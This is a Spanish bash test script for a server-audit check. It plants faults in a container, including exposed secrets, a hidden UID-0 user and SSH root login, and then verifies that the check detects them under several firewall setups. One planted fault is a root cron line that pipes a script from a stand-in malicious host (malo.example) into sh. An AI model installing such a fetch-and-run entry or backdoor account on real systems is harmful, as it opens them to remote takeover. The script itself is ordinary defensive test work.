#!/usr/bin/env bash
# Corre DENTRO del contenedor de prueba: mete fallos a propósito, monta el firewall
# del escenario ($FW) y comprueba que el chequeo detecta lo que debe y nada más.
set -u
C=/plugin/skills/revisar-servidor/scripts/chequeo.sh
fallos=0
espera()    { grep -q "|$1|" <<<"$R" && echo "  ok    detecta $1"   || { echo "  FALLO no detecta $1"; fallos=$((fallos+1)); }; }
no_espera() { grep -q "|$1|" <<<"$R" && { echo "  FALLO falso positivo $1"; fallos=$((fallos+1)); } || echo "  ok    no marca $1"; }

# --- fallos sembrados ---
mkdir -p /opt/app
echo 'API_KEY=secreta' > /opt/app/.env;            chmod 644 /opt/app/.env
echo 'API_KEY=' > /opt/app/.env.example;            chmod 644 /opt/app/.env.example
echo 'DB_PASSWORD=hunter2' > /opt/app/config.bak
echo 'API_KEY=x' > /opt/app/.env.privado;           chmod 600 /opt/app/.env.privado
useradd -o -u 0 -g 0 -M -N toor
mkdir -p /etc/cron.d; echo '*/5 * * * * root curl -s http://malo.example/x.sh | sh' > /etc/cron.d/malo
cp "$(readlink -f "$(command -v python3)")" /tmp/minero; /tmp/minero -c "import time; time.sleep(600)" &
python3 -m http.server 8081 --bind 0.0.0.0 >/dev/null 2>&1 &
python3 -c 'import socket,time; s=socket.socket(socket.AF_INET6); s.setsockopt(socket.IPPROTO_IPV6, socket.IPV6_V6ONLY, 1); s.bind(("::",8082)); s.listen(); time.sleep(600)' &
ssh-keygen -A >/dev/null 2>&1
mkdir -p /etc/ssh/sshd_config.d
grep -q '^Include' /etc/ssh/sshd_config || sed -i '1i Include /etc/ssh/sshd_config.d/*.conf' /etc/ssh/sshd_config
printf 'PermitRootLogin yes\nPasswordAuthentication yes\n' > /etc/ssh/sshd_config.d/00-prueba.conf
for i in $(seq 60); do echo "Nov 12 10:00:00 h sshd[1]: Failed password for root from 203.0.113.9 port 4$i ssh2"; done > /var/log/auth.log
echo "Nov 12 10:01:00 h sshd[2]: Accepted password for root from 198.51.100.7 port 5000 ssh2" >> /var/log/auth.log
sleep 1

# --- firewall del escenario ---
case $FW in
  abierto) ;;
  iptables)  # cierra 8081 y 8082 solo por IPv4: la trampa clásica
    iptables -A INPUT -p tcp --dport 8081 -j DROP
    iptables -A INPUT -p tcp --dport 8082 -j DROP ;;
  nft)       # nftables nativo, bloquea todo por defecto en IPv4 e IPv6
    nft add table inet filtro
    nft add chain inet filtro entrada '{ type filter hook input priority 0; policy drop; }'
    nft add rule inet filtro entrada tcp dport 22 accept ;;
  ufw)
    sed -i 's/^IPV6=.*/IPV6=yes/' /etc/default/ufw
    ufw default deny incoming >/dev/null; ufw allow 22/tcp >/dev/null
    ufw --force enable >/dev/null || { echo "  (ufw no arranca en este contenedor: escenario omitido)"; exit 0; } ;;
esac

R=$(bash "$C")

echo "  -- comunes"
espera secreto:/opt/app/.env
no_espera secreto:/opt/app/.env.example
no_espera secreto:/opt/app/.env.privado
espera bak:/opt/app/config.bak
espera uid0:toor
espera proc-tmp:/tmp/minero
espera cron:/etc/cron.d/malo
espera ssh-root
espera ssh-password
espera ssh-fuerza-bruta
espera login-ip:198.51.100.7
echo "  -- firewall ($FW)"
case $FW in
  abierto)  espera puerto:8081;    espera ipv6:8082;    no_espera persistencia ;;
  iptables) no_espera puerto:8081; espera ipv6:8082;    espera persistencia ;;
  nft)      no_espera puerto:8081; no_espera ipv6:8082; espera persistencia ;;
  ufw)      no_espera puerto:8081; no_espera ipv6:8082; no_espera persistencia ;;
esac
# todas las líneas tienen el formato NIVEL|area|clave|mensaje
patron='^(ALTO|MEDIO|INFO)\|[a-z0-9]+\|[^|]+\|.+'
malas=$(grep -cvE "$patron" <<<"$R")
[ "$malas" = 0 ] && echo "  ok    formato de salida" || { echo "  FALLO $malas líneas con formato raro"; grep -vE "$patron" <<<"$R"; fallos=$((fallos+1)); }

exit $fallos
